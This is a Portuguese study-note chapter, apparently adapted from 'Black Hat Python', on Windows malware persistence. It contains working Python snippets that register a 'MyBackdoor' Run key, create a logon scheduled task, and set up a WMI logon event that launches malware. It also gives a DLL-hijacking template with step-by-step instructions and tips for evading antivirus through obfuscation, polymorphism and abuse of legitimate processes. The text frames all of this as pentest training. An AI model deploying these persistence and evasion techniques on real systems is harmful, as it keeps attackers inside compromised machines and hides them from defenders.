---
tipo: referência
notion_id: 1c3b843c69aa81929b2bd77fb16f0cb6
fonte_url: https://app.notion.com/p/1c3b843c69aa81929b2bd77fb16f0cb6
titulo_original: Capítulo 12 - Técnicas Avançadas de Persistência
caminho_original:
- GDS Defence
- Conteúdo
- 'Biblioteca '
- Biblioteca
- Black Hat Python
- Capítulos
tags_originais: []
ultima_edicao_origem: '2025-03-27T17:46:52.322Z'
tags:
- area/programacao-e-automacao
- tipo/referencia
- origem/gds-defence
- estudo/capitulo
- tema/linguagens-e-algoritmos
- tecnologia/python
estado_importacao: completa
fonte_exportacao: 99 - Anexos/GDS Defence/Conteúdo/Biblioteca/Biblioteca/Black Hat Python/Capítulos/Capítulo 12 - Técnicas Avançadas de Persistência 1c3b843c69aa81929b2bd77fb16f0cb6.md
cobertura_conteudo: completa
responsavel: gds_area_04
estado_pendencia: sem_pendencias_identificadas
pendencias: []
papel_estudo: capitulo
obra: Black Hat Python
capitulo: 12
ordem_leitura: 24
---
# 12 - Técnicas Avançadas de Persistência

[[04 - Programação e automação/Livros/Black Hat Python/00 - Índice - Black Hat Python|Black Hat Python]]  ·  [[04 - Programação e automação/Livros/Black Hat Python/11 - Automatizando a Análise de Memória com o Volatility|← Anterior]]

Capítulo: 12
Tópico: Scripts

# **Capítulo 12: Técnicas Avançadas de Persistência**

A persistência é uma técnica crítica usada por malwares para garantir que eles sobrevivam a reinicializações, tentativas de correção, ou outros esforços para removê-los de um sistema. Para pentesters e invasores, garantir que um backdoor permaneça ativo em um sistema comprometido é uma prioridade ao realizar um ataque.

Neste capítulo, vamos explorar várias técnicas avançadas de persistência no Windows e como elas podem ser implementadas. Vamos abordar técnicas que envolvem desde o uso de registros do Windows até o abuso de serviços e tarefas agendadas, além de discutir técnicas mais avançadas, como a persistência usando DLL hijacking.

## **Objetivos deste capítulo:**

- Implementar persistência por meio de registros do Windows.
- Configurar persistência usando tarefas agendadas.
- Implementar técnicas de DLL hijacking para persistência.

## **Persistência com o Registro do Windows**

O registro do Windows oferece várias maneiras de garantir que um programa seja executado automaticamente quando o sistema for iniciado. Uma das técnicas mais comuns de persistência envolve adicionar uma chave ao registro do Windows na chave **Run**, que é executada automaticamente no login do usuário.

Aqui está um exemplo de como configurar persistência no registro usando Python:

```python
import winreg
import os

def persist():
    # Obtém o caminho completo do executável do malware
    file_path = os.path.abspath(__file__)

    # Abre a chave do registro para adicionar a entrada
    key = winreg.OpenKey(winreg.HKEY_CURRENT_USER, "Software\\Microsoft\\Windows\\CurrentVersion\\Run", 0, winreg.KEY_SET_VALUE)

    # Define o valor da chave para executar o malware no login
    winreg.SetValueEx(key, "MyBackdoor", 0, winreg.REG_SZ, file_path)
    winreg.CloseKey(key)

    print("[*] Persistência configurada no registro.")

persist()
```

Neste código:

- **`winreg.OpenKey()`** abre a chave **Run** no registro, que contém programas configurados para iniciar automaticamente no login do usuário.
- **`winreg.SetValueEx()`** adiciona uma entrada que faz com que o script seja executado automaticamente sempre que o usuário fizer login no sistema.

Essa técnica é simples, mas eficaz. No entanto, ela pode ser detectada por programas de segurança que monitoram alterações no registro.

## **Persistência com Tarefas Agendadas**

Outra técnica comum para persistência no Windows é a criação de uma tarefa agendada que executa o malware periodicamente ou quando determinadas condições são atendidas, como o login do usuário.

Aqui está um exemplo de como criar uma tarefa agendada usando Python:

```python
import os

def schedule_persistence():
    # Obtém o caminho completo do executável do malware
    file_path = os.path.abspath(__file__)

    # Comando para criar uma tarefa agendada que executa o malware a cada login
    command = f"schtasks /create /sc onlogon /tn \"MyBackdoor\" /tr \"{file_path}\" /f"
    os.system(command)

    print("[*] Tarefa agendada configurada.")

schedule_persistence()
```

Neste código:

- **`schtasks`** é um comando do Windows que permite criar, modificar e excluir tarefas agendadas. O parâmetro `/create` cria uma nova tarefa agendada, enquanto `/sc onlogon` garante que a tarefa seja executada toda vez que o usuário fizer login.
- O malware será executado automaticamente no login, garantindo sua persistência.

## **Persistência com DLL Hijacking**

O **DLL hijacking** é uma técnica avançada de persistência que envolve substituir ou carregar uma DLL (biblioteca de vínculo dinâmico) maliciosa em vez de uma legítima. Muitos aplicativos no Windows carregam DLLs automaticamente, e se um invasor puder colocar sua própria DLL no caminho de busca de uma aplicação, a DLL maliciosa será carregada, executando código com os privilégios da aplicação.

## **Como Funciona o DLL Hijacking**

Quando um programa precisa de uma DLL, ele procura a DLL em uma lista de diretórios. Se o invasor puder substituir ou injetar uma DLL maliciosa em um desses diretórios, o programa legítimo acabará carregando a DLL maliciosa, permitindo a execução de código arbitrário.

**Passos para executar o DLL hijacking:**

1. Identifique um aplicativo vulnerável que carrega uma DLL de um diretório em que o invasor pode gravar.
2. Crie uma versão maliciosa da DLL com o mesmo nome da DLL original.
3. Coloque a DLL maliciosa no diretório que o aplicativo usa para carregar a DLL legítima.
4. Quando o aplicativo for executado, ele carregará a DLL maliciosa, que pode executar código arbitrário.

Aqui está um exemplo básico de como você pode criar uma DLL maliciosa que exibe uma mensagem e, em seguida, carrega a DLL original:

## **Código da DLL Maliciosa (em C):**

```c
#include <windows.h>

BOOL WINAPI DllMain(HINSTANCE hinstDLL, DWORD fdwReason, LPVOID lpvReserved) {
    if (fdwReason == DLL_PROCESS_ATTACH) {
        MessageBox(NULL, "Malicious DLL Loaded!", "DLL Hijacking", MB_OK);
    }
    return TRUE;
}
```

Esse código cria uma simples DLL que exibe uma caixa de mensagem quando carregada, mas em uma aplicação real, você poderia adicionar funcionalidades maliciosas adicionais, como abrir uma backdoor ou executar comandos arbitrários.

Depois de compilar a DLL, você pode substituir a DLL original em um diretório acessível ao atacante.

## **Persistência Avançada com WMI**

O **Windows Management Instrumentation (WMI)** é uma infraestrutura que permite aos administradores de sistema realizar tarefas de gerenciamento. Ele também pode ser abusado por invasores para configurar scripts maliciosos que são executados automaticamente quando certos eventos ocorrem, como o login do usuário ou a inicialização do sistema.

Aqui está um exemplo de script que configura persistência usando um evento WMI:

```python
import os

def wmi_persistence():
    # Comando para configurar um evento WMI que executa o malware no login do usuário
    command = (
        'powershell "Register-WmiEvent -Query \\"Select * from '
        'Win32_LogonSession\\" -Action {Start-Process '
        '\\"C:\\caminho\\para\\malware.exe\\"}"'
    )
    os.system(command)

    print("[*] Persistência via WMI configurada.")

wmi_persistence()

```

Neste script:

- Usamos o comando **`Register-WmiEvent`** do PowerShell para registrar um evento WMI que monitora logons de usuário e executa o malware sempre que um novo logon é detectado.

## **Bypass de Controles de Segurança**

Muitas dessas técnicas de persistência são detectáveis por soluções de segurança modernas, como antivírus e software de detecção de intrusão. No entanto, existem algumas práticas que os atacantes podem usar para tentar contornar esses controles:

1. **Ofuscação de Código**: Ofuscar o código ou usar criptografia pode ajudar a evitar que o malware seja detectado por softwares de segurança.
2. **Polimorfismo**: Modificar o código malicioso de forma dinâmica cada vez que ele for executado pode dificultar a detecção baseada em assinaturas.
3. **Abuso de Processos Legítimos**: Algumas técnicas de persistência envolvem o abuso de processos legítimos do sistema operacional, como o uso do **svchost.exe** ou de outros binários confiáveis para ocultar a presença do malware.

### **Conclusão**

Neste capítulo, exploramos várias técnicas avançadas de persistência no Windows, desde as simples, como a modificação do registro, até técnicas mais complexas, como o DLL hijacking e a persistência por meio de eventos WMI. A persistência é uma parte crucial de qualquer ataque, pois garante que o invasor mantenha o acesso ao sistema, mesmo após reinicializações ou tentativas de correção.

Estas técnicas, embora poderosas, são também passíveis de detecção por ferramentas de segurança bem configuradas. Como sempre, é fundamental que essas técnicas sejam usadas exclusivamente em testes de penetração autorizados ou em cenários de segurança defensiva, para garantir que os sistemas possam ser protegidos contra essas ameaças.
